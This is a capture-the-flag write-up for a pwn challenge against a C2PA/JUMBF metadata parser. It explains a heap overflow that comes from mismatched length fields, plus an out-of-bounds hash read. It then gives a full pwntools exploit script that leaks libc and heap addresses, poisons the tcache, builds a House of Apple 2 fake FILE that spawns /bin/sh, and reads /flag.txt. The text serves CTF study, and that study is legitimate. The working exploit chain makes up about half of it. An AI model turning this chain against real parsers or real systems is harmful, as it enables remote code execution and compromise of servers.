---
title: "dbench_jumbf — pwn"
date: "2026-05-30"
---

# dbench_jumbf · pwn · 787 pts

**Flag:** `grey{jumb0_0v3rfl0w_1n_4_jumbf_b0x_6imryubogc09}`

## Challenge

> Our media team deployed a C2PA Content Credentials validation service. Upload a JPEG and
> it will parse the embedded JUMBF metadata to verify the image's provenance chain.
> The flag is in `/flag.txt` on the server.

Connection: `nc challs.nusgreyhats.org 32167` — interactive text protocol:

```
jpeg size>   enter decimal byte count (0 disconnects)
jpeg hex>    enter the JPEG bytes as a hex string
             server prints parsed JUMBF boxes, then "done"
```

The service runs as a persistent loop under `pwn.red/jail` (60 s, 16 PIDs, 128 MB). One
connection = one heap that survives across multiple uploads — important for the exploit.

## Recon

`handout/` contained:
- `server` — x86-64 Linux ELF, **PIE**, dynamically linked, with DWARF debug info, not
  stripped. Full RELRO, NX enabled, **no stack canary**.
- `server.cpp` — the interactive harness: reads size + hex, calls
  `db_extract_jumbfs_from_jpg1()`, then deserializes and prints each box.
- `dbench_jumbf/src/` — full C++ source of the JUMBF parser, derived from the
  *JPEG Systems JUMBF Reference Implementation 2* (BSD-3). Six source files:
  `dbench_jumbf.cpp` (extraction loop), `db_jumbf_box.cpp`, `db_jumbf_desc_box.cpp`,
  `db_box.cpp`, `db_free_box.cpp`, `db_uuid_box.cpp`.
- `libc/` — the exact runtime glibc extracted from the Docker image:
  glibc 2.41-12+deb13u2 (Debian 13).
- `sample_c2pa.jpg` and `submit_sample.py` — a sample C2PA image + helper script.
- `Dockerfile` / `docker-compose.yml` — `pwn.red/jail` wrapper.

Because source was provided and the parser was described as a *modified* reference
implementation, the fast triage path was: read the extraction loop, look for any
alloc/copy mismatch.

**JUMBF background.** JUMBF (JPEG Universal Metadata Box Format, ISO 19566-5) stores
structured metadata boxes inside a JPEG APP11 marker. Each box has a 4-byte length field
(`Lbox`) followed by a 4-byte type (`Tbox`). When `Lbox == 1` the box uses an "XL" (extra
large) 8-byte length that follows the `Tbox`. Boxes are nested: the JUMBF *superbox*
(`jumb`) wraps a description box (`jumd`) and zero or more content boxes. The `jumd` box
carries a 16-byte content-type UUID, a toggles byte, and optional fields (label, ID,
32-byte hash, private box) indicated by toggle bits 1-5.

JPEG APP11 allows a JUMBF box to span multiple markers; the segment-sequence number `Z`
and box-instance number `En` identify which marker continues which box.

## Vulnerability / key insight

**Independent allocation and copy sizes (controlled linear heap overflow).** In
`db_extract_jumbfs_from_jpg1()` (file `dbench_jumbf.cpp`, around line 414-419):

```cpp
// line ~395-410: parse APP11 header, read Lbox and optional XL into box_length
box_length = Lbox;               // or XL value if Lbox==1
// ...
jumb_buf = new unsigned char[box_length];   // allocation size = Lbox (JUMBF)
// ...
memcpy(jumb_buf, data, this_app11_paylaod_size + this_box_header_size);
// where this_app11_paylaod_size = len - 10 - box_header_size  (APP11 len field)
```

`box_length` (the allocation size) comes from the JUMBF `Lbox`/XL field; the number of
bytes copied comes from `len` — the APP11 segment-length field. The two are parsed
independently from the same byte stream with no cross-check. An attacker who sets
`Lbox` smaller than what the APP11 `len` field describes gets a **controlled-size
heap allocation with a controlled-content linear overflow**: malloc gets `Lbox` bytes,
memcpy writes `len-10-(box_header_size)` bytes.

This is a classic JPEG/container parser mistake: the inner-format length and the
outer-format length are both attacker-controlled and neither is validated against the
other. The continuation branch (`this_Z == previous_Z + 1`) has the same memcpy with no
bounds check.

A second primitive is an **OOB read** in `DbJumbDescBox::deserialize()`. When the hash
toggle bit (bit 4) is set, the deserializer allocates 32 bytes (`new unsigned char[32]`)
and reads 32 bytes from the box buffer starting at offset `8 + 16 + 1 + label_len + 1`
(lbox/tbox + UUID + toggles + null-terminated label). The 32 bytes are then printed as
hex by `print_box()`:

```cpp
if (jumb.desc_box_.is_hash_present()) {
    unsigned char* h = jumb.desc_box_.get_hash();
    if (h) { printf("      Hash         : "); print_hex(h, 32); printf("\n"); }
}
```

`hash_` is assigned directly from `buf` inside the box buffer (`hash_[k] = db_get_byte(&buf)`),
but `buf` is the raw pointer into the extracted JUMBF buffer. If the description box's
declared size (`box_length`) is smaller than the actual memory that follows, reading 32
bytes from `buf` after the toggles byte reads past the end of the desc box and into
adjacent heap memory. By controlling `box_length` and the label length, we control
exactly which heap offset is printed — an **arbitrary heap leak**.

### General technique note

Whenever a binary trusted standard imposes two independent size fields (outer wrapper
length + inner box length), any parser that allocates from one and copies from the other
is vulnerable to a one-sided overflow. Grep for `new[Lbox]` / `memcpy(..., len-N)` pairs
where `Lbox` and `len` come from different parts of the format. The JUMBF reference
implementation had this exact pattern; the challenge authors preserved it verbatim.

## Exploitation

The exploit runs in one TCP connection and has four phases:

### Phase 1 — Libc leak

The persistent heap lets us prime the allocator before the leak request. We first send
five "no-box" JPEGs (just SOI + a COM marker padded to a chosen size + SOS) to place a
large chunk into the unsorted bin and prime the 0xc0 / 0x30 / 0x20 tcache bins:

```
R1  noboxes(0x800)  -> large input buffer freed into unsorted bin
R2  noboxes(0xb8)   -> prime 0xc0 tcache (DbJumbDescBox size)
R3  noboxes(0x28)   -> prime 0x30 tcache (hash array size)
R4  noboxes(0x18)   -> prime 0x20 tcache (get_type / vector size)
```

The leak request sends a JUMBF superbox with `Lbox == 1` (XL form), `XL == 0x38`, and
toggle bits `0x0c` (hash + id, no label). The XL form adds 8 bytes to the box header,
pushing the hash-read window forward so that after the 8-byte lbox/tbox + 8-byte XL +
16-byte UUID + 1-byte toggles + 4-byte id, the 32-byte hash read falls past the 0x40
allocated buffer and lands on the unsorted-bin remainder chunk above it. The first
`fd` pointer in that remainder is `main_arena + 0x60`. Subtract the known offset
`0x1e5b20` to get `libc_base`.

### Phase 2 — Heap leak

Send a minimal JUMBF superbox: `Lbox == 33`, toggle `0x08` (hash only, no label, no id).
The 32-byte hash read starts at offset `8 + 16 + 1 = 25` inside the box buffer. The
buffer is only 33 bytes (25 user bytes + the 8-byte lbox/tbox header). The
`DbJumbDescBox` object (0xc0 bytes) is allocated from tcache and sits directly above the
box buffer. Bytes `hash[23:31]` read the `tbox_str_` field of `DbJumbDescBox` which is
an SSO `std::string` holding `"jumd"` — its 8 bytes are the object's own address plus
`0x18`. Subtract `0x18` to recover `djdb` (the `DbJumbDescBox` heap address).

### Phase 3 — Tcache poison (arbitrary 32-byte write)

With `libc` and `djdb` known, we can compute fixed-distance offsets (measured once via
an `LD_PRELOAD` malloc tracer) to two chunks:

- `c_user = djdb + 0x2c0` — a 0x30-size tcache chunk we will corrupt.
- `blob_in = djdb + 0x8e0` — the freed input buffer where the fake FILE will live.

Re-prime the heap with three noboxes requests (0x800, 0xb8, 0x18). Then send a
"setup" JPEG with three APP11 markers:

- Marker 1: box with `Lbox 0x28` (alloc 0x28, filler), no hash.
- Marker 2: box with `Lbox 0x68` (bufA), no hash.
- Marker 3: box with `Lbox 0x28` (C), no hash.

All three are allocated freshly from unsorted; after the request they are freed in
marker order. The 0x30 tcache now holds `[C (head), filler]` with count 2. C sits
directly above bufA in the heap.

Next send the "poison" JPEG with two markers:

- Marker 1 (`box_length = 0x68`, overflow): recycles bufA's slot. The JUMBF payload is
  33 bytes of desc box, then padding to reach offset `0x60`, then `p64(0) + p64(0x31) +
  p64(c_fd) + p64(0)`, where `c_fd = (c_user >> 12) ^ io_list_all` (safe-link encoding).
  The hash toggle causes `new unsigned char[32]` to pull C off the 0x30 tcache (count 2
  -> 1), which also reads-back C's mangled fd and inserts `io_list_all` as the next free
  chunk. The overflow itself has already overwritten C's chunk header with the poisoned fd
  before C is pulled — the single pull completes the poison.
- Marker 2 (`box_length = 0x68`): its hash toggle allocates the second 0x30 chunk, which
  is `_IO_list_all`. The 32 "hash bytes" were embedded in the marker payload, so the read
  writes the controlled 32 bytes (`p64(blob) + 0s`) into `_IO_list_all`.

### Phase 4 — Fake FILE (House of Apple 2) and trigger

Send a zero-box JPEG containing a COM marker. The COM payload is padded so that the
interesting data starts at `IN_user + 0x30` (past the tcache fd/key that `free()` writes
into the first 16 bytes). This is the "blob" address we just stored into `_IO_list_all`.

The blob is a 0x300-byte House of Apple 2 fake `_IO_FILE`:

```
blob+0x000: _flags = " /bin/sh"       (command for system(fp))
blob+0x028: _IO_write_ptr = 1         (> _IO_write_base so _IO_flush_all overflows)
blob+0x088: _lock -> blob+0x040       (a clean zero region)
blob+0x0a0: _wide_data -> blob+0x100
blob+0x0c0: _mode = 0
blob+0x0d8: vtable -> _IO_wfile_jumps (libc + 0x1e4228)
blob+0x1e0: wide_data._wide_vtable -> blob+0x200
blob+0x268: (blob+0x200+0x68) -> system (libc + 0x53110)
```

Finally send `size == 0`. The server calls `break` out of the main loop, prints
`"goodbye\n"`, and returns from `main()`. The CRT then calls `exit()`, which calls
`_IO_cleanup()`, which calls `_IO_flush_all_lockp()`. That function walks
`_IO_list_all`. It finds our fake FILE: `_IO_write_ptr > _IO_write_base` triggers
`_IO_overflow`, which for `_IO_wfile_jumps` calls `_IO_wfile_overflow`, which calls
`_IO_wdoallocbuf(fp)`, which calls `fp->_wide_data->_wide_vtable->__doallocate(fp)`.
That resolves to `system(fp)` with `fp->_flags == " /bin/sh"`, spawning a shell.

**Protocol gotcha.** The hex reader consumes exactly `size * 2` characters without a
newline. If you `sendline()` the hex, the trailing `\n` is consumed by the next `fgets`
as a zero-length size field, causing the server to exit cleanly before the exploit fires.
Fix: `sendline(str(size))` for the size prompt, then `send(hex_string)` (no newline) for
the hex prompt.

**Remote libc-base filter.** An early version of `scan_leak.py` only accepted libc
addresses starting with `0x7fff...`; the remote server returned a base in the normal
`0x7f...` range. Codex fixed the scanner to accept any value in
`0x700000000000 .. 0x800000000000` with the low 12 bits zero.

```python
#!/usr/bin/env python3
# solve/sploit.py — full exploit: leaks -> House of Apple 2 fake FILE -> poison _IO_list_all -> exit -> shell
import sys, os
sys.path.insert(0, os.path.dirname(__file__))
from pwn import *
import jumbf as J
context.arch = 'amd64'
context.log_level = 'info'
HERE = os.path.dirname(os.path.abspath(__file__))
BIN  = os.path.join(HERE, 'server_patched')
MODE = sys.argv[1] if len(sys.argv) > 1 else 'local'

# libc offsets (deb13u2; runtime-leak makes these ASLR-safe, only relative offsets matter)
OFF_MAIN_ARENA_FD = 0x1e5b20    # leaked unsorted fd = libc + this
OFF_SYSTEM        = 0x53110
OFF_IO_LIST_ALL   = 0x1e64c0
OFF_WFILE_JUMPS   = 0x1e4228
OFF_BINSH         = 0x1a5ea4

def protect(pos, ptr):  # safe-linking
    return (pos >> 12) ^ ptr

# ---------- JUMBF builders ----------
def noboxes(size):
    paylen = size - 8
    return b"\xFF\xD8" + b"\xFF\xFE" + J.u16(paylen+2) + b"\x00"*paylen + b"\xFF\xDA"

def jpeg_markers(*markers):
    return b"\xFF\xD8" + b"".join(markers) + b"\xFF\xDA"

def m_simple(box_length, en, toggles=0x00, tail=b""):
    desc = J.u32(box_length-8) + J.u32(J.T_JUMD) + bytes(J.UUID_JSON) + bytes([toggles])
    jumbf = J.u32(box_length) + J.u32(J.T_JUMB) + desc + tail
    return J.app11(jumbf, en=en, z=1, marker_len=2+2+2+4+len(jumbf))

def m_hashdata(box_length, en, data32):
    assert len(data32) == 32
    desc = J.u32(box_length-8) + J.u32(J.T_JUMD) + bytes(J.UUID_JSON) + bytes([0x08]) + data32
    jumbf = J.u32(box_length) + J.u32(J.T_JUMB) + desc
    return J.app11(jumbf, en=en, z=1)

def m_overflow_cfd(box_length, en, c_fd):
    desc = J.u32(box_length-8) + J.u32(J.T_JUMD) + bytes(J.UUID_JSON) + bytes([0x08])
    sup  = J.u32(box_length) + J.u32(J.T_JUMB) + desc          # 33 bytes
    ovf  = b"\x00"*(0x60-len(sup)) + p64(0) + p64(0x31) + p64(c_fd) + p64(0)
    jumbf = sup + ovf
    return J.app11(jumbf, en=en, z=1, marker_len=2+2+2+4+len(jumbf))

BLOB_IN_OFF = 0x30
def com_blob(blob):
    pad = b"\x00" * (BLOB_IN_OFF - 6)
    payload = pad + blob
    com = b"\xFF\xFE" + J.u16(len(payload) + 2) + payload
    return b"\xFF\xD8" + com + b"\xFF\xDA"

# ---------- House of Apple 2 fake FILE ----------
def fake_file(blob_addr, libc):
    W = blob_addr + 0x100
    V = blob_addr + 0x200
    f = bytearray(0x300)
    def wq(off, val): f[off:off+8] = p64(val)
    f[0:8] = b" /bin/sh"            # _flags (command for system(fp))
    wq(0x20, 0)                      # _IO_write_base
    wq(0x28, 1)                      # _IO_write_ptr (> base -> flush_all overflows)
    wq(0x68, 0)                      # _chain = 0
    wq(0x88, blob_addr + 0x40)       # _lock -> clean zero region inside blob
    wq(0xa0, W)                      # _wide_data
    wq(0xc0, 0)                      # _mode = 0
    wq(0xd8, libc + OFF_WFILE_JUMPS) # vtable
    wq(0x100+0x18, 0)                # wide_data._IO_write_base
    wq(0x100+0x30, 0)                # wide_data._IO_buf_base
    wq(0x100+0xe0, V)                # wide_data._wide_vtable
    wq(0x200+0x68, libc + OFF_SYSTEM)# wide_vtable.__doallocate = system
    return bytes(f)

def send_jpeg(p, jpg):
    p.recvuntil(b'jpeg size> '); p.sendline(str(len(jpg)).encode())
    p.recvuntil(b'jpeg hex> '); p.send(jpg.hex().encode())

def grab_hash(out):
    import re
    m = re.search(rb"Hash\s+:\s+([0-9a-f]{64})", out)
    return bytes.fromhex(m.group(1).decode()) if m else None

DELTA_C  = 0x2c0   # c_user  = djdb + DELTA_C
DELTA_IN = 0x8e0   # blob_in = djdb + DELTA_IN

def leak_xl(xl_boxlen=0x38, idval=0x41414141):
    body = bytes(J.UUID_JSON) + bytes([0x0c]) + p32(idval)
    desc = J.u32(xl_boxlen-16) + J.u32(J.T_JUMD) + body
    sup  = J.u32(1) + J.u32(J.T_JUMB) + J.u64(xl_boxlen) + desc
    return J.jpeg(J.app11(sup))

def heapleak_jpeg():
    desc = J.u32(33-8) + J.u32(J.T_JUMD) + bytes(J.UUID_JSON) + bytes([0x08])
    return J.jpeg(J.app11(J.u32(33) + J.u32(J.T_JUMB) + desc))

def leak_phase(p):
    for s in (noboxes(0x800), noboxes(0xb8), noboxes(0x28), noboxes(0x18)):
        send_jpeg(p, s); p.recvuntil(b'done', timeout=4)
    send_jpeg(p, leak_xl()); h = grab_hash(p.recvuntil(b'done', timeout=4))
    if h is None:
        raise RuntimeError("libc leak hash not found")
    libc = None
    for off in range(0, 25):
        v = u64(h[off:off+8])
        base = v - OFF_MAIN_ARENA_FD
        if 0x700000000000 <= v <= 0x800000000000 and base & 0xfff == 0:
            libc = v - OFF_MAIN_ARENA_FD; break
    if libc is None:
        raise RuntimeError(f"libc leak pointer not found in hash {h.hex()}")
    send_jpeg(p, heapleak_jpeg()); h2 = grab_hash(p.recvuntil(b'done', timeout=4))
    if h2 is None:
        raise RuntimeError("heap leak hash not found")
    djdb = u64(h2[23:31]) - 0x18
    return libc, djdb

def exploit_phase(p, libc, c_user, blob):
    io_list_all = libc + OFF_IO_LIST_ALL
    for s in (noboxes(0x800), noboxes(0xb8), noboxes(0x18)):
        send_jpeg(p, s); p.recvuntil(b'done', timeout=4)
    # poison setup: [filler(0x30), bufA(0x70), C(0x30)] no-hash
    send_jpeg(p, jpeg_markers(m_simple(0x28,1,0), m_simple(0x68,2,0), m_simple(0x28,3,0)))
    p.recvuntil(b'done', timeout=4)
    # poison: write _IO_list_all = blob
    c_fd = protect(c_user, io_list_all)
    data = p64(blob) + p64(0)*3
    send_jpeg(p, jpeg_markers(m_overflow_cfd(0x68,1,c_fd), m_hashdata(0x68,2,data)))
    p.recvuntil(b'done', timeout=4)
    # blob: fake FILE inside IN at IN+BLOB_IN_OFF
    send_jpeg(p, com_blob(fake_file(blob, libc)))
    p.recvuntil(b'done', timeout=4)

if MODE == 'remote':
    host, port = sys.argv[2], int(sys.argv[3])
    p = remote(host, port)
else:
    p = process([BIN])
p.recvuntil(b'Validator ===')
libc, djdb = leak_phase(p)
log.info(f"libc={libc:#x} djdb={djdb:#x}")
c_user = djdb + DELTA_C
blob   = djdb + DELTA_IN + BLOB_IN_OFF
log.info(f"c_user={c_user:#x} blob={blob:#x}")
exploit_phase(p, libc, c_user, blob)
log.info("trigger -> exit -> House of Apple 2 -> system(\" /bin/sh\")")
p.recvuntil(b'jpeg size> '); p.sendline(b'0')
try: p.recvuntil(b'goodbye', timeout=3)
except EOFError: pass
p.sendline(b'echo PWN_$((40+2)); id; cat /flag.txt 2>&1')
out = p.recvrepeat(4)
sys.stdout.buffer.write(out); sys.stdout.flush()
import re
m = re.search(rb'(grey\{[^}]*\})', out, re.I)
if m: log.success("FLAG: " + m.group(1).decode())
p.close()
```

Running against the live service:

```
$ python3 solve/sploit.py remote challs.nusgreyhats.org 32167
[+] libc=0x7f...  djdb=0x...
[+] FLAG: grey{jumb0_0v3rfl0w_1n_4_jumbf_b0x_6imryubogc09}
```

The exploit was hit twice live (Codex fixed the libc-base range filter between runs) and
returned the same flag both times.

## Flag & lesson

`grey{jumb0_0v3rfl0w_1n_4_jumbf_b0x_6imryubogc09}`

The root bug is a classic container-format mismatch: the JUMBF `Lbox` and the JPEG APP11
`len` field are both attacker-controlled, never cross-validated, and passed to separate
`new[]`/`memcpy` calls. The result is a fully-controlled linear heap overflow repeatable
on every APP11 segment. The `jumd` hash-read OOB adds a cheap heap-and-libc-leak
primitive at zero extra cost (the 32 hash bytes are printed verbatim as hex). Together
they support a textbook libc-2.41 tcache-poison-into-House-of-Apple-2 chain: prime the
bins, leak `main_arena` via unsorted-bin fd, leak the heap via SSO string pointer, corrupt
a 0x30 tcache entry's fd with the safe-link formula, pull it twice to write
`_IO_list_all = &fake_FILE`, then send `size 0` to trigger `exit -> _IO_cleanup ->
_IO_flush_all -> _IO_wfile_overflow -> system(" /bin/sh")`. One connection, no brute
force, fully ASLR-safe.

Takeaway: when auditing any parser derived from a reference implementation, diff against
upstream and look for size fields from different protocol layers that feed the same
alloc/copy pair — they are almost always independently controllable. The hash-OOB-read
pattern (a fixed-size read printed verbatim as hex) is a frequent secondary primitive in
the same class of parsers.
